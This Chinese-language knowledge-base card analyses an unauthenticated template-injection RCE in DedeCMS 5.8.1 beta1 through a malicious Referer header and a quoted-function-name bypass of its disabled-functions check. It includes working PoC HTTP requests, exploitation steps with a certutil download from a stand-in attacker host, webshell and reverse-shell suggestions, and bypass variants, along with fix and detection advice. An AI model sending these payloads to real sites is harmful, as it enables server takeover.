---
id: web-php-rce-dedecms-581-flink-showmsg-referer-ssti-doublequote-bypass
title: DedeCMS 5.8.1 beta1 plus/flink.php Referer 注入 ShowMsg 模板：DedeTemplate 缓存 include + 双引号函数名绕过 CheckDisabledFunctions 前台 RCE
type: scenario
domain: web
path: web/php/rce
technique: dedecms-showmsg-referer-template-injection
tags:
- php
- dedecms
- cms
- ssti
- template-injection
- referer
- rce
- disable-functions-bypass
- unauth
cve: []
severity: critical
confidence: high
affected_versions: DedeCMS v5.8.1 beta 1
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:28:18+08:00'
  notes: 已对照原文与14张图核对：flink.php 图09 dopost=save 验证码失败 ShowMsg(msg,-1)、图07/08 Referer payload 与 location='desktop-075pieh\a1ex 执行回显、图10-13 LoadString/Display/WriteCache/GetResult、图14 CheckDisabledFunctions 均一致。重点修正：原文图14 实为 if ($token[0] = '306' && in_array(...)) 赋值而非 == 比较（&& 优先级使其等价于 in_array 文本匹配），且检查位于 if (!defined('DEDEDISFUN')) 分支（原卡误写为仅在定义时生效），已按源图改正；将原卡 T_CONSTANT_ENCAPSED_STRING 的错标删除。版本按原文标记 DedeCMS v5.8.1 beta 1（图02/03/06 安装页显示 V5.8.1）。无 CVE、无 sources/source_url。未复跑 PoC
url: /docs/web/php/rce/web-php-rce-dedecms-581-flink-showmsg-referer-ssti-doublequote-bypass/
draft: false
kb_aliases:
- DedeCMS 5.8.1 SSTI RCE
- plus/flink.php Referer 注入
- ShowMsg HTTP_REFERER 模板注入
- DedeTemplate LoadString RCE
- CheckDisabledFunctions 双引号绕过
- Steven Seeley DedeCMS
---

## 一句话结论

DedeCMS v5.8.1 beta1 的 `plus/flink.php?dopost=save` 在验证码错误时以 `gourl=-1` 调用 `ShowMsg()`，该函数把 `HTTP_REFERER` 原样拼进要交给 `DedeTemplate::LoadString` 渲染的模板字符串；攻击者把 Referer 设为 `<?php "system"(whoami);die;/*`，模板缓存文件写盘后由 `Display()` include，PHP 代码即被执行，而 `CheckDisabledFunctions` 按完整 token 文本匹配禁用函数名、未剥离引号，用双引号包住 `"system"` 即可绕过，形成前台未授权 RCE。

## 原理

- **入口**：`plus/flink.php` 在 `dopost == 'save'` 时先取 `$validate` 与 `GetCkVdValue()` 比对，不通过就 `ShowMsg('验证码不正确!', '-1'); exit();`。不传验证码即可稳定走到 `ShowMsg`。
- **污点进入模板**：`include/common.func.php` 的 `ShowMsg($msg, $gourl, ...)` 中，当 `$gourl == -1` 时执行 `$gourl = isset($_SERVER['HTTP_REFERER']) ? $_SERVER['HTTP_REFERER'] : '';`，随后把 `$gourl` 直接拼进 JS：`$func .= "var pgo=0; function JumpUrl(){ if(pgo==0){ location='$gourl'; pgo=1; } }"`，再拼进 `$msg` 整体，最后 `$tpl = new DedeTemplate(); $tpl->LoadString($msg); $tpl->Display();`。全程没有对 Referer 做模板/标签过滤。
- **模板落盘**：`DedeTemplate::LoadString($str)` 把 `$str` 存为 `sourceString`，用 `md5($str)` 生成 `data/tplcache/string_<hash>.inc` 缓存名并调用 `ParseTemplate()`；`Display()` 调用 `WriteCache()`，`WriteCache()` 用 `GetResult()` 的返回值写入缓存文件，然后 `include $this->cacheFile;`。
- **GetResult 拼 PHP 头**：`GetResult()` 在 `$this->sourceString` 前拼接 `<'.'?php ... ?'.'>` 代码头，并用 `preg_replace("/\?"."[ \r\n\t]{0,}"."\?php/", "", ...)` 处理标签，返回整个字符串。攻击者 Referer 中的 `<?php ... ?>` 原样保留在返回串中，写进 `.inc` 缓存文件后就是合法 PHP 代码。
- **为什么能执行**：`Display()` 对缓存文件执行 `include`，PHP 解析器遇到攻击者注入的 `<?php "system"(whoami);die;/*` 就执行 `system('whoami')`；`die;` 结束脚本，`/*` 注释掉后面剩余的 HTML/JS，避免语法错误。
- **过滤绕过**：`WriteCache()` 在写盘前调用 `CheckDisabledFunctions($result, $errmsg)`。源码中该检查位于 `if (!defined('DEDEDISFUN'))` 分支（未定义 `DEDEDISFUN` 时执行；定义了则整段检查被跳过）：用 `token_get_all_nl($str)` 取 token，对数组 token 执行 `if ($token[0] = '306' && in_array($token[1], $disabled_functions))`。注意这里是赋值 `=` 而非比较 `==`，按 `&&` 优先级实际等价于 `$token[0] = ('306' && in_array(...))`，token 类型判断形同虚设，真正的门槛是 `$token[1]` 与 `$cfg_disable_funs`（`phpinfo,eval,exec,passthru,shell_exec,system,proc_open,popen,curl_exec,...`）的完整 token 文本精确匹配。`"system"` 是 T_CONSTANT_ENCAPSED_STRING，`$token[1]` 带双引号为 `"system"`，与列表里的 `system` 不相等，`in_array` 不命中；而 PHP 允许把字符串表达式当函数名调用，于是 `"system"(whoami)` 在运行期仍调用 `system`。这是“黑名单匹配完整 token 文本但未剥离引号，且语言支持动态函数名”的绕过。
- **复现证据**：原文在 Windows 环境（phpstudy）实测，响应中 `location='` 后直接出现 `desktop-075pieh\a1ex`，即 `whoami` 的真实输出，证明代码已执行。
- **同类入口**：原文列出同样以 `gourl=-1` 调用 `ShowMsg` 的其它前台页面：`/plus/flink.php?dopost=save`、`/plus/recommend.php`、`/plus/posttocar.php?id=1337`、`/plus/download.php?aid=1337`、`/plus/showphoto.php?aid=1337`、`/plus/users_products.php?oid=1337`、`/plus/users-do.php?fmdo=sendMail`。

## 触发条件

- 目标为 DedeCMS v5.8.1 beta 1（原文影响范围；其它版本以是否同样把 Referer 拼入 `ShowMsg` 模板为准）。
- `plus/flink.php` 等前台入口可直接访问，`dopost=save` 分支无需登录、无需有效验证码。
- `data/tplcache/` 目录可写（DedeCMS 默认需要可写以生成模板缓存）。
- 模板引擎的 `CheckDisabledFunctions` 在未定义 `DEDEDISFUN` 时执行，且可被双引号函数名绕过（若已定义 `DEDEDISFUN`，整段检查被跳过，同样不拦利用）。
- PHP 未禁用 `system` 等函数，或目标环境允许动态函数调用。

## 利用步骤

1. 确认目标为 DedeCMS 5.8.1 beta1，前台 `plus/` 目录可访问。
2. 发送 `GET /plus/flink.php?dopost=save`，不携带验证码参数，使代码进入 `ShowMsg('验证码不正确!', '-1')`。
3. 将 `Referer` 设为恶意 PHP 片段，如 `<?php "system"(whoami);die;/*`（双引号包住函数名以绕过 `CheckDisabledFunctions`）。
4. 观察响应：缓存文件被 `include` 后，命令输出出现在页面 `location='` 附近；若返回正常提示页说明未执行，检查版本/过滤分支。
5. 把 `whoami` 换成 `whoami`/`ipconfig`/`certutil -urlcache -f http://attacker/shell.exe ...` 等命令，或直接写 webshell、反弹 shell。
6. 若 `flink.php` 不可用，依次尝试原文列出的其它 `ShowMsg` 入口（`recommend.php`、`posttocar.php`、`download.php`、`showphoto.php` 等）。

## PoC

```http
GET /plus/flink.php?dopost=save HTTP/1.1
Host: target
Referer: <?php "system"(whoami);die;/*
Connection: close
```

响应中可见命令输出（原文 Windows 测试机回显 `desktop-075pieh\a1ex`）。通用化 PoC：

```http
GET /plus/flink.php?dopost=save&cmd=whoami HTTP/1.1
Host: target
Referer: <?php "system"($_GET['cmd']);die;/*
Connection: close
```

（第二条把命令改为 `cmd` 参数可控；实际利用时也可直接写入 `<?php "system"("cmd /c whoami");die;/*`。`"system"` 的双引号是绕过 `CheckDisabledFunctions` 的关键，不要去掉。）

## 变体与关联

- **入口变体**：任何最终以 `gourl=-1` 调用 `ShowMsg` 且未登录可达的 `plus/*.php` 都可承载同一 Referer 注入，原文已验证 `/plus/recommend.php` 同样有效。
- **绕过变体**：`CheckDisabledFunctions` 对 token 的完整文本做精确匹配且未剥离引号，`'system'`（单引号）、`"syste"."m"` 拼接、`$a='sys'.'tem';$a(...)`、`base64_decode` 后变量函数等都能绕过；若目标已定义 `DEDEDISFUN`，整段检查被跳过，连绕过都不需要。
- **写入点变体**：除 JS `location='...'` 外，`ShowMsg` 中 `$msg`、`$gourl` 还会进入 `href='...'`、`document.write(...)` 等多处字符串，均未做模板安全处理；同理可构造 `{dede:php}` 标签形式（是否命中取决于 `ParseTemplate` 的标签解析）。
- **关联**：同 CMS 的其它模板注入/代码执行卡：[[web-php-rce-dedecms-field-tag-runphp-stored-injection]]（后台字段标签 `runphp=yes` 二阶注入）、[[web-php-rce-dedecms-template-tag-source-substr-replace-waf-bypass]]（后台模板源码 + 动态函数绕过）。本卡是前台未授权、无需后台的入口。
- **修复说明**：原文称官方最新正式版为 DedeCMS V5.7.80，建议升级；5.8.1 为 beta 版本。

## 检测与防御

- **修复**：升级到已修复版本；对 `ShowMsg` 的 `$gourl` 做严格白名单/URL 校验（如仅允许站内相对路径），不要直接把 Referer 拼入模板或 JavaScript 字符串。
- **模板引擎**：模板字符串来源必须是可信文件，不允许运行时由用户输入 `LoadString`；`CheckDisabledFunctions` 这类 token 黑名单不能作为安全边界，应改为语法/AST 白名单或彻底禁止模板内 PHP。
- **加固**：`data/tplcache` 目录禁止 Web 直接访问并监控新增/变化的 `.inc` 文件；`open_basedir`、`disable_functions` 作为纵深防御（注意动态函数可绕过文本黑名单）。
- **检测**：请求日志中 Referer 含 `<?php`、`{dede:`、`system`、`"system"` 等模板/代码特征；访问 `plus/flink.php?dopost=save` 等入口时 Referer 异常；Web 进程派生 `whoami`、`cmd`、`certutil` 等子进程。
